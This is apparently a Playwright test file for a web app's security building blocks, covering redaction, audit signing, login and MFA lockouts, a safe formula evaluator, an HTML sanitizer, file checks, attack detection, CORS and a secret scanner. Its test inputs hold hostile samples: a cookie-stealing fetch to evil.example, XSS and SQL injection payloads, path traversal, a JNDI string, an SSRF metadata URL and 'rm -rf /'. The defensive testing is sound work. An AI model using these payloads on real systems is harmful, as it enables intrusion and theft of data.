import { test, expect } from '@playwright/test';
import fs from 'node:fs';
import path from 'node:path';
import { execSync } from 'node:child_process';
import '../helpers/env';   // loads web/.env.local before any app module reads it
import * as M_agent_core from '../../lib/agent/core';
import * as M_rateLimit from '../../lib/rateLimit';
import * as M_safeMath from '../../lib/safeMath';
import * as M_security_alerts from '../../lib/security/alerts';
import * as M_security_audit from '../../lib/security/audit';
import * as M_security_cors from '../../lib/security/cors';
import * as M_security_env from '../../lib/security/env';
import * as M_security_files from '../../lib/security/files';
import * as M_security_loginGuard from '../../lib/security/loginGuard';
import * as M_security_mfa from '../../lib/security/mfa';
import * as M_security_patterns from '../../lib/security/patterns';
import * as M_security_redact from '../../lib/security/redact';
import * as M_security_sender from '../../lib/security/sender';

/**
 * The security building blocks on their own, without a server: redaction, the signed audit chain,
 * the wrong-password and wrong-code rules, the formula reader that replaced eval, the HTML cleaner,
 * file checks, attack patterns, CORS, environment checks and the From-address rule. Plus two checks
 * over the source: every API route has a guard, and no secret is written into the code.
 */

test.describe('Redaction', () => {
  test('passwords, tokens, keys and sealed secrets never reach a log', async () => {
    const { redact, maskEmail, redactString } = M_security_redact;
    const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk';
    const out = redact({
      password: 'hunter22!', newPassword: 'x', apiKey: 'abc', nested: { refresh_token: 'r', Authorization: 'Bearer abcdefghijklmnopqrstuv' },
      note: `token ${jwt} and bgp_abcdefghijklmnop1234 and enc:v1:ab12cd34:QUJDREVGR0hJSktMTU5PUFFSU1RVVg==`,
      keep: 'ordinary text', count: 3, ok: true,
    });
    expect(out.password).toBe('[redacted]');
    expect(out.newPassword).toBe('[redacted]');
    expect(out.apiKey).toBe('[redacted]');
    expect(out.nested.refresh_token).toBe('[redacted]');
    expect(out.nested.Authorization).toBe('[redacted]');
    expect(out.note).not.toContain(jwt);
    expect(out.note).toContain('[jwt]');
    expect(out.note).toContain('[key]');
    expect(out.note).toContain('[sealed]');
    expect(out.keep).toBe('ordinary text');
    expect(out.count).toBe(3);
    expect(maskEmail('priya@acme.com')).toBe('p***@acme.com');
    expect(redact({ who: 'priya@acme.com' }, { emails: 'mask' }).who).toBe('p***@acme.com');
    expect(redactString('Authorization: Bearer sk-or-v1-0123456789abcdef0123')).not.toMatch(/0123456789abcdef/);
  });
});

test.describe('Signed audit chain', () => {
  const make = async (n: number) => {
    const { auditKeys, macOf } = M_security_audit;
    const key = auditKeys()[0];
    const recs: any[] = [];
    let prev = '';
    for (let i = 0; i < n; i++) {
      const data: any = {
        v: 1, action: `test.event.${i}`, outcome: 'success', severity: 'info', at: new Date(Date.UTC(2026, 11, 14, 10, 0, i)).toISOString(),
        actor: { id: null, email: 'a@e2e.test', role: 'admin' }, ip: '203.0.113.9', ua: 'test', target: null, detail: { i }, prev, kid: key.id,
      };
      data.mac = macOf(data, key.key);
      prev = data.mac;
      recs.push({ id: `r${i}`, tenant_id: 't', kind: 'security_event', title: data.action, data, created_at: data.at });
    }
    return recs;
  };

  test('an untouched run verifies', async () => {
    const { verifyEvents } = M_security_audit;
    const r = verifyEvents(await make(5));
    expect(r).toMatchObject({ checked: 5, valid: 5, ok: true });
  });

  test('a changed entry, a forged one and a removed one are all caught', async () => {
    const { verifyEvents } = M_security_audit;
    const changed = await make(5);
    changed[2].data.detail = { i: 999 };                         // edited after it was written
    expect(verifyEvents(changed).tampered).toEqual(['r2']);

    const relabelled = await make(3);
    relabelled[1].title = 'auth.login.succeeded';                // the visible title no longer matches
    expect(verifyEvents(relabelled).tampered).toEqual(['r1']);

    const forged = await make(3);
    forged[1].data.mac = 'f'.repeat(64);                         // made up without the key
    expect(verifyEvents(forged).ok).toBe(false);

    const gap = (await make(5)).filter((r) => r.id !== 'r2');   // one removed from the middle
    const g = verifyEvents(gap);
    expect(g.missing_before).toEqual(['r3']);
    expect(g.ok).toBe(false);
  });

  test('entries signed by another environment are reported, not called tampered', async () => {
    const { verifyEvents } = M_security_audit;
    const recs = await make(4);
    recs[1].data.kid = 'otherkey';
    const r = verifyEvents(recs);
    expect(r.unknown_key).toBe(1);
    expect(r.tampered).toEqual([]);
    expect(r.ok).toBe(true);
  });

  test('canonical JSON does not depend on key order', async () => {
    const { canonical } = M_security_audit;
    expect(canonical({ b: 1, a: { d: [1, { y: 2, x: 1 }], c: null } })).toBe(canonical({ a: { c: null, d: [1, { x: 1, y: 2 }] }, b: 1 }));
  });
});

test.describe('Wrong passwords and wrong codes', () => {
  test('progressive waits after 3, a lock after 10, cleared by the right password', async () => {
    const { assess, afterFailure, afterSuccess, emptyGuard, LOGIN_POLICY } = M_security_loginGuard;
    let s = emptyGuard('u1');
    const t0 = Date.parse('2026-12-14T10:00:00Z');
    for (let i = 0; i < 3; i++) { expect(assess(s, t0 + i, null).ok).toBe(true); s = afterFailure(s, t0 + i).state; }
    const held = assess(s, t0 + 10, null);
    expect(held).toMatchObject({ ok: false, reason: 'slow_down' });
    expect(assess(s, t0 + 1_500, null).ok).toBe(true);           // 1 s after the 3rd
    s = afterFailure(s, t0 + 1_500).state;                         // 4th: now 2 s
    expect(assess(s, t0 + 2_500, null).ok).toBe(false);
    expect(assess(s, t0 + 3_600, null).ok).toBe(true);
    // to ten
    let t = t0 + 4_000; let lockedNow = false;
    for (let i = 4; i < LOGIN_POLICY.lockAfter; i++) { t += 61_000; const f = afterFailure(s, t); s = f.state; lockedNow = f.lockedNow; }
    expect(lockedNow).toBe(true);
    expect(s.fails.length).toBe(LOGIN_POLICY.lockAfter);
    expect(assess(s, t + 120_000, null)).toMatchObject({ ok: false, reason: 'locked' });
    expect(assess(s, t + LOGIN_POLICY.lockMs + 1, null).ok).toBe(true);   // the lock ends
    s = afterSuccess(s, t + LOGIN_POLICY.lockMs + 1, null).state;
    expect(s.fails).toEqual([]);
    expect(s.locked_until).toBeNull();
  });

  test('a known device gets past a lock (no lock-out by strangers) until the hard limit', async () => {
    const { assess, afterFailure, afterSuccess, emptyGuard, LOGIN_POLICY } = M_security_loginGuard;
    const t0 = Date.parse('2026-12-14T10:00:00Z');
    let s = afterSuccess(emptyGuard('u2'), t0, { h: 'dev-known', ua: 'Chrome', ip: '1.1.1.1' }).state;
    let t = t0;
    for (let i = 0; i < LOGIN_POLICY.lockAfter; i++) { t += 61_000; s = afterFailure(s, t).state; }
    expect(assess(s, t + 61_000, 'dev-new')).toMatchObject({ ok: false, reason: 'locked' });
    expect(assess(s, t + 61_000, 'dev-known').ok).toBe(true);
    for (let i = LOGIN_POLICY.lockAfter; i < LOGIN_POLICY.hardLockAfter; i++) { t += 1_000; s = afterFailure(s, t).state; }
    expect(assess(s, t + 61_000, 'dev-known')).toMatchObject({ ok: false, reason: 'locked' });
  });

  test('a new device is flagged, but not the very first one', async () => {
    const { afterSuccess, emptyGuard } = M_security_loginGuard;
    const first = afterSuccess(emptyGuard('u3'), 1, { h: 'a', ua: 'x', ip: '1' });
    expect(first.newDevice).toBe(false);
    expect(first.firstDevice).toBe(true);
    const same = afterSuccess(first.state, 2, { h: 'a', ua: 'x', ip: '1' });
    expect(same.newDevice).toBe(false);
    const other = afterSuccess(same.state, 3, { h: 'b', ua: 'y', ip: '2' });
    expect(other.newDevice).toBe(true);
    expect(other.state.devices.map((d) => d.h)).toEqual(['b', 'a']);
  });

  test('device ids are kept only as keyed hashes; junk ids are ignored', async () => {
    const { deviceHash, deviceLabel } = M_security_loginGuard;
    const id = 'a'.repeat(48);
    expect(deviceHash(id)).toMatch(/^[0-9a-f]{32}$/);
    expect(deviceHash(id)).not.toContain(id);
    expect(deviceHash('short')).toBeNull();
    expect(deviceHash('<script>alert(1)</script>xxxxxxxxxx')).toBeNull();
    expect(deviceLabel('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0 Safari/537.36')).toBe('Chrome on macOS');
    expect(deviceLabel('python-requests/2.31')).toBe('a script');
  });

  test('five wrong two-step codes lock code entry', async () => {
    const { mfaAfterFailure, mfaAssess, MFA_POLICY } = M_security_mfa;
    let s: any = {};
    let last: any;
    for (let i = 0; i < MFA_POLICY.lockAfter; i++) { last = mfaAfterFailure(s, 1000 + i); s = { ...s, ...last }; }
    expect(last.lockedNow).toBe(true);
    expect(mfaAssess(s, 2000).ok).toBe(false);
    expect(mfaAssess(s, 1000 + MFA_POLICY.lockMs + 10).ok).toBe(true);
  });

  test('sessions: the start time survives a refresh, and workspace rules pick who needs two-step', async () => {
    const { sessionStartedAt, mfaRequiredFor } = M_agent_core;
    expect(sessionStartedAt({ iat: 2000, amr: [{ method: 'password', timestamp: 1000 }, { method: 'totp', timestamp: 1500 }] })).toBe(1_000_000);
    expect(sessionStartedAt({ iat: 2000 })).toBe(2_000_000);
    const t = (p: string) => ({ features_jsonb: { security: { require_mfa: p } } });
    expect(mfaRequiredFor(t('none'), 'admin')).toBe(false);
    expect(mfaRequiredFor(t('managers'), 'admin')).toBe(true);
    expect(mfaRequiredFor(t('managers'), 'agent')).toBe(false);
    expect(mfaRequiredFor(t('everyone'), 'agent')).toBe(true);
    expect(mfaRequiredFor({}, 'admin')).toBe(false);
  });
});

test.describe('Calculated fields never run code', () => {
  test('arithmetic works as before', async () => {
    const { evaluateFormula } = M_safeMath;
    expect(evaluateFormula('12 * 3.5')).toBe(42);
    expect(evaluateFormula('(100 * 2) * (1 + (18 / 100))')).toBeCloseTo(236);
    expect(evaluateFormula('2 + 3 * 4 - 6 / 2')).toBe(11);
    expect(evaluateFormula('-5 + +2')).toBe(-3);
    expect(evaluateFormula('10 % 4')).toBe(2);
    expect(evaluateFormula('round(2.345, 2) + Math.max(1, 7, 3) + min(4, 2) + abs(-1) + floor(1.9) + ceil(0.1)')).toBeCloseTo(2.35 + 7 + 2 + 1 + 1 + 1);
    expect(evaluateFormula('1.5e2')).toBe(150);
  });

  test('anything that is not arithmetic gives nothing and runs nothing', async () => {
    const { evaluateFormula } = M_safeMath;
    (globalThis as any).__pwned = false;
    for (const bad of [
      'alert(1)', 'globalThis.__pwned = true', '(() => { globalThis.__pwned = true })()', 'constructor.constructor("return process")()',
      'this', 'process.exit(1)', '1; 2', '1 +', '(1 + 2', '1 + 2)', 'fetch("https://evil.example/" + document.cookie)', '"a" + 1',
      '[1,2]', '1 === 1', 'Math.random()', 'eval("1")', '', ' ', '1/0',
    ]) expect(evaluateFormula(bad), bad).toBeNull();
    expect((globalThis as any).__pwned).toBe(false);
  });

  test('the quote form no longer runs formulas as JavaScript', async () => {
    const src = fs.readFileSync(path.join(__dirname, '../../app/dashboard/ClientDashboard.tsx'), 'utf8');
    expect(src).not.toMatch(/new Function\(/);
    expect(src).toContain('evaluateFormula(f)');
  });
});

test.describe('Quote documents are cleaned before they are shown or printed', () => {
  test('scripts, handlers and javascript: links go; layout stays', async ({ page }) => {
    const ts = await import('typescript');
    const src = fs.readFileSync(path.join(__dirname, '../../lib/security/sanitizeHtml.ts'), 'utf8');
    const js = ts.transpileModule(src, { compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2020 } }).outputText;
    await page.setContent('<html><body></body></html>');
    await page.addScriptTag({ content: `(function(){var exports={};${js};window.__clean=exports.sanitizeDocumentHtml;})();` });
    const dirty = `<style>.q{color:red}</style><div class="q" onclick="steal()">Quote <b>QN-1</b></div>
      <img src="x" onerror="window.__xss=1"><script>window.__xss=2</script><iframe src="https://evil.example"></iframe>
      <a href="javascript:alert(1)">pay</a><a href=" JaVaScRiPt:alert(1)">pay2</a><a href="https://ok.example">site</a>
      <object data="evil.swf"></object><embed src="x"><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example">
      <svg><a xlink:href="javascript:alert(1)"><text>x</text></a><animate attributeName="href" to="javascript:alert(1)"/></svg>
      <form action="https://evil.example"><button formaction="javascript:alert(1)">go</button></form>
      <div style="background:url(javascript:alert(1))">s</div><iframe srcdoc="<script>parent.__xss=3</script>"></iframe>
      <img src="data:text/html;base64,PHNjcmlwdD4=" ><img src="data:image/png;base64,iVBORw0KGgo=">`;
    const clean: string = await page.evaluate((h) => (window as any).__clean(h), dirty);
    for (const bad of [/<script/i, /onerror/i, /onclick/i, /javascript:/i, /<iframe/i, /<object/i, /<embed/i, /<base/i, /http-equiv/i, /srcdoc/i, /data:text\/html/i]) {
      expect(clean, String(bad)).not.toMatch(bad);
    }
    expect(clean).toContain('<b>QN-1</b>');
    expect(clean).toContain('.q{color:red}');
    expect(clean).toContain('https://ok.example');
    expect(clean).toContain('data:image/png');
    // and nothing ran while cleaning
    expect(await page.evaluate(() => (window as any).__xss)).toBeUndefined();
    const whole: string = await page.evaluate((h) => (window as any).__clean(h), '<!DOCTYPE html><html><head><title>t</title><script>x()</script></head><body onload="x()"><p>hi</p></body></html>');
    expect(whole.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(whole).not.toMatch(/<script|onload/i);
  });
});

test.describe('Files', () => {
  test('programs are refused by name everywhere, scripts in mail to clients', async () => {
    const { blockedName } = M_security_files;
    for (const n of ['setup.exe', 'invoice.pdf.exe', 'INVOICE.PDF.EXE', 'run.bat', 'x.ps1', 'a.vbs', 'b.jar', 'c.msi', 'd.scr', 'e.lnk', 'f.hta', 'app.apk', 'x.exe.']) {
      expect(blockedName(n), n).not.toBeNull();
    }
    for (const n of ['page.html', 'tool.js', 'macro.xlsm', 'deploy.sh']) {
      expect(blockedName(n), n).toBeNull();                       // company data may hold them
      expect(blockedName(n, { strict: true }), n).not.toBeNull(); // never sent to a client
    }
    for (const n of ['quote.pdf', 'price list.xlsx', 'logo.svg', 'photo.JPG', 'notes.txt', 'archive.zip', 'datasheet.docx']) {
      expect(blockedName(n, { strict: true }), n).toBeNull();
    }
    expect(blockedName('invoice‮fdp.exe')).toMatch(/hidden characters/);   // right-to-left override trick
    expect(blockedName('')).not.toBeNull();
  });

  test('a renamed program is caught by its content', async () => {
    const { dangerousContent } = M_security_files;
    expect(dangerousContent(Buffer.from('MZ\x90\x00\x03\x00\x00\x00', 'binary'), 'report.pdf')).toMatch(/Windows program/);
    expect(dangerousContent(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1]), 'image.png')).toMatch(/Linux program/);
    expect(dangerousContent(Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 7, 0]), 'doc.pdf')).toMatch(/Mac program/);
    expect(dangerousContent(Buffer.from('#!/bin/sh\nrm -rf /'), 'notes.txt')).toMatch(/script/);
    expect(dangerousContent(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'), 'logo.svg')).toMatch(/script/);
    expect(dangerousContent(Buffer.from('<!DOCTYPE html><script>x</script>'), 'quote.pdf')).toMatch(/web page/);
    expect(dangerousContent(Buffer.from('%PDF-1.7\n'), 'quote.pdf')).toBeNull();
    expect(dangerousContent(Buffer.from([0x89, 0x50, 0x4e, 0x47]), 'logo.png')).toBeNull();
    expect(dangerousContent(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>'), 'logo.svg')).toBeNull();
  });
});

test.describe('Detection', () => {
  test('attack patterns in an address are recognised; ordinary searches are not', async () => {
    const { suspiciousIn } = M_security_patterns;
    expect(suspiciousIn('/api/inbox?q=<script>alert(1)</script>')).toContain('xss');
    expect(suspiciousIn('/api/inbox?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E')).toContain('xss');
    expect(suspiciousIn("/api/quotes?id=1' OR '1'='1")).toContain('sqli');
    expect(suspiciousIn('/api/x?id=1 UNION SELECT password FROM users')).toContain('sqli');
    expect(suspiciousIn('/api/files?path=../../etc/passwd')).toContain('traversal');
    expect(suspiciousIn('/api/files?path=%2e%2e%2f%2e%2e%2fetc')).toContain('traversal');
    expect(suspiciousIn('/api/x?u=${jndi:ldap://evil}')).toContain('injection');
    expect(suspiciousIn('/api/x?url=http://169.254.169.254/latest/meta-data')).toContain('ssrf');
    for (const ok of ['/api/inbox?q=steel pipes 2 inch', '/api/datasheets?q=O-ring&limit=50', '/api/quotes?status=Won%20%26%20Closed', '/api/leads?q=Smith-Jones']) {
      expect(suspiciousIn(ok), ok).toEqual([]);
    }
  });

  test('counters raise credential stuffing after five accounts fail from one address', async () => {
    const { observe, resetDetection, THRESHOLDS } = M_security_alerts;
    resetDetection();
    const lines: string[] = [];
    const orig = console.error;
    console.error = (...a: any[]) => { lines.push(a.map(String).join(' ')); };
    try {
      for (let i = 0; i < THRESHOLDS.stuffing.accounts; i++) {
        await observe({ tenantId: null, event: { action: 'auth.login.failed', ip: '203.0.113.77', ua: 'bot', severity: 'low', detail: { account: `acct${i}` } } as any });
      }
    } finally { console.error = orig; }
    expect(lines.some((l) => l.includes('threat.credential_stuffing') && l.includes('203.0.113.77'))).toBe(true);
    // and only once per window
    const before = lines.length;
    console.error = (...a: any[]) => { lines.push(a.map(String).join(' ')); };
    try { await observe({ tenantId: null, event: { action: 'auth.login.failed', ip: '203.0.113.77', ua: 'bot', severity: 'low', detail: { account: 'acct-more' } } as any }); }
    finally { console.error = orig; }
    expect(lines.slice(before).some((l) => l.includes('threat.credential_stuffing'))).toBe(false);
  });

  test('a sliding window forgets old hits', async () => {
    const { tally, tallyDistinct, resetDetection } = M_security_alerts;
    resetDetection();
    expect(tally('k', 1000, 0)).toBe(1);
    expect(tally('k', 1000, 500)).toBe(2);
    expect(tally('k', 1000, 1600)).toBe(1);
    expect(tallyDistinct('d', 'a', 1000, 0)).toBe(1);
    expect(tallyDistinct('d', 'a', 1000, 10)).toBe(1);
    expect(tallyDistinct('d', 'b', 1000, 20)).toBe(2);
    expect(tallyDistinct('d', 'c', 1000, 1015)).toBe(2);   // 'a' (at 10) aged out, 'b' (at 20) still counts
  });
});

test.describe('Requests', () => {
  test('CORS names its origins; no wildcard', async () => {
    const { originAllowed, corsHeaders } = M_security_cors;
    expect(originAllowed(null, 'cma.bloomgard.co')).toBe(true);
    expect(originAllowed('https://cma.bloomgard.co', 'cma.bloomgard.co')).toBe(true);
    expect(originAllowed('https://localhost', 'cma.bloomgard.co')).toBe(true);
    expect(originAllowed('https://evil.example', 'cma.bloomgard.co')).toBe(false);
    expect(originAllowed('https://cma.bloomgard.co.evil.example', 'cma.bloomgard.co')).toBe(false);
    expect(originAllowed('null', 'cma.bloomgard.co')).toBe(false);
    const h = corsHeaders(new Request('https://cma.bloomgard.co/api/x', { headers: { origin: 'https://evil.example' } }));
    expect(h['Access-Control-Allow-Origin']).toBeUndefined();
    expect(corsHeaders(new Request('https://cma.bloomgard.co/api/x', { headers: { origin: 'capacitor://localhost' } }))['Access-Control-Allow-Origin']).toBe('capacitor://localhost');
    const routes = ['send-email', 'send-quote', 'ask-ai'].map((r) => fs.readFileSync(path.join(__dirname, `../../app/api/${r}/route.ts`), 'utf8'));
    for (const r of routes) expect(r).not.toMatch(/Access-Control-Allow-Origin['"]?\s*:\s*['"]\*/);
  });

  test('body and list limits', async () => {
    const { maxBodyFor, clampLimit, ruleFor } = M_rateLimit;
    expect(maxBodyFor('/api/auth/login')).toBe(16 * 1024);
    expect(maxBodyFor('/api/signup')).toBe(16 * 1024);
    expect(maxBodyFor('/api/send-quote')).toBe(10 * 1024 * 1024);
    expect(clampLimit('5000', 200, 1000)).toBe(1000);
    expect(clampLimit('-1', 200, 1000)).toBe(200);
    expect(clampLimit('abc', 15, 40)).toBe(15);
    expect(clampLimit(7.9, 15, 40)).toBe(7);
    expect(ruleFor('/api/auth/login')?.name).toBe('login');
    expect(ruleFor('/api/auth/mfa')?.name).toBe('mfa');
    expect(ruleFor('/api/auth/state')?.name).toBe('api');
  });

  test('From addresses: only the workspace\'s own', async () => {
    const { senderAllowed } = M_security_sender;
    const rules = { own: 'sales@acme.com', domain: 'acme.com' };
    expect(senderAllowed('sales@acme.com', rules)).toBe(true);
    expect(senderAllowed('Billing <billing@acme.com>', rules)).toBe(true);
    expect(senderAllowed('support@bloomgard.co', rules)).toBe(true);
    expect(senderAllowed('sales@jeevanecotex.com', rules)).toBe(false);
    expect(senderAllowed('ceo@bloomgard.co', rules)).toBe(false);
    expect(senderAllowed('x@acme.com.evil.example', rules)).toBe(false);
    expect(senderAllowed('a@b', rules)).toBe(false);
    expect(senderAllowed('anyone@gmail.com', { own: 'me@gmail.com', domain: '' })).toBe(false);
    expect(senderAllowed('me@gmail.com', { own: 'me@gmail.com', domain: '' })).toBe(true);
  });
});

test.describe('Secrets and settings', () => {
  test('the environment check names what is missing, weak or exposed, never values', async () => {
    const { checkEnv } = M_security_env;
    const serviceJwt = `eyJhbGciOiJIUzI1NiJ9.${Buffer.from(JSON.stringify({ role: 'service_role' })).toString('base64url')}.c2ln`;
    const r = checkEnv({ NEXT_PUBLIC_SUPABASE_URL: 'https://x.supabase.co', NEXT_PUBLIC_SUPABASE_ANON_KEY: serviceJwt, SUPABASE_SERVICE_ROLE_KEY: 'k', CMA_SECRETS_KEY: 'short', NEXT_PUBLIC_STRIPE_SECRET: 'x' });
    expect(r.exposed.join(' ')).toMatch(/service-role key/);
    expect(r.exposed).toContain('NEXT_PUBLIC_STRIPE_SECRET');
    expect(r.weak.join(' ')).toMatch(/CMA_SECRETS_KEY/);
    expect(r.missing).toEqual(expect.arrayContaining(['RESEND_API_KEY', 'CRON_SECRET']));
    expect(r.ok).toBe(false);
    expect(JSON.stringify(r)).not.toContain(serviceJwt);
    const good = checkEnv({ NEXT_PUBLIC_SUPABASE_URL: 'https://x.supabase.co', NEXT_PUBLIC_SUPABASE_ANON_KEY: `eyJhbGciOiJIUzI1NiJ9.${Buffer.from(JSON.stringify({ role: 'anon' })).toString('base64url')}.c2ln`, SUPABASE_SERVICE_ROLE_KEY: 'k' });
    expect(good.exposed).toEqual([]);
    expect(good.ok).toBe(true);
  });

  test('no secret is written into the code', async () => {
    const root = path.join(__dirname, '../../..');
    // tracked files, and new ones not yet committed (gitignored files such as .env.local are left out)
    const files = execSync('git ls-files --cached --others --exclude-standard', { cwd: root, encoding: 'utf8' }).split('\n')
      .filter((f) => /\.(ts|tsx|js|mjs|cjs|json|sql|md|yml|yaml|env|toml|html)$/.test(f) && !/package-lock|node_modules|\.env\.example$/.test(f));
    const PATTERNS: Array<[string, RegExp]> = [
      ['a Supabase service-role JWT', /eyJ[\w-]{10,}\.eyJ[\w-]*cm9sZSI6InNlcnZpY2Vfcm9sZS[\w-]*\.[\w-]{20,}/],
      ['a Resend key', /\bre_[A-Za-z0-9]{8}_[A-Za-z0-9]{20,}/],
      ['an OpenRouter key', /\bsk-or-v1-[0-9a-f]{32,}/],
      ['an Anthropic key', /\bsk-ant-[A-Za-z0-9_-]{30,}/],
      ['an OpenAI-style key', /\bsk-(proj-)?[A-Za-z0-9]{40,}/],
      ['a private key', /-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----/],
      ['a Bloomgard plugin key', /\bbgp_[A-Za-z0-9_-]{30,}/],
      ['a GitHub token', /\bgh[pousr]_[A-Za-z0-9]{36,}/],
      ['an AWS key', /\bAKIA[0-9A-Z]{16}\b/],
    ];
    const hits: string[] = [];
    for (const f of files) {
      let text = '';
      try { text = fs.readFileSync(path.join(root, f), 'utf8'); } catch { continue; }
      if (text.length > 3_000_000) continue;
      for (const [what, re] of PATTERNS) if (re.test(text)) hits.push(`${f}: ${what}`);
    }
    expect(hits, hits.join('\n')).toEqual([]);
  });

  test('every API route checks its caller, or is a named public route with its own key', async () => {
    const api = path.join(__dirname, '../../app/api');
    const walk = (d: string): string[] => fs.readdirSync(d, { withFileTypes: true }).flatMap((e) => e.isDirectory() ? walk(path.join(d, e.name)) : e.name === 'route.ts' ? [path.join(d, e.name)] : []);
    const GUARDS = /withCtx\(|guard\(|requireTenant\(|authenticate\(|authenticateDetailed\(|callerTenant\(/;
    // each of these authenticates in its own way; adding a route here needs a reason
    const PUBLIC: Record<string, RegExp> = {
      'auth/login': /signInWithPassword/,                           // email + password, counted per account
      'signup': /provisionWorkspace/,                               // creates a new workspace; rate limited
      'cron/tick': /CRON_SECRET/,                                   // the scheduler's shared secret
      'inbound-email': /svix-signature/,                            // Resend's signed webhook
      'public/automations/[id]': /findApp\(token\)|findTenantByInboundToken/,
      'public/plugin': /verifyAppCall/,                             // signed plugin calls
      'public/plugin/spec': /GET/,                                  // the published vocabulary, nothing private
      'public/quotes': /authorization/,                             // the workspace's Inbound API token
      'public/share/[token]': /token/,                              // the client link's token
      'public/integration/signin': /anonKey/,                       // only the public URL and key
    };
    const bad: string[] = [];
    for (const f of walk(api)) {
      const rel = path.relative(api, path.dirname(f)).split(path.sep).join('/');
      const src = fs.readFileSync(f, 'utf8');
      if (GUARDS.test(src)) continue;
      if (PUBLIC[rel] && PUBLIC[rel].test(src)) continue;
      bad.push(rel);
    }
    expect(bad, `routes with no caller check: ${bad.join(', ')}`).toEqual([]);
  });
});
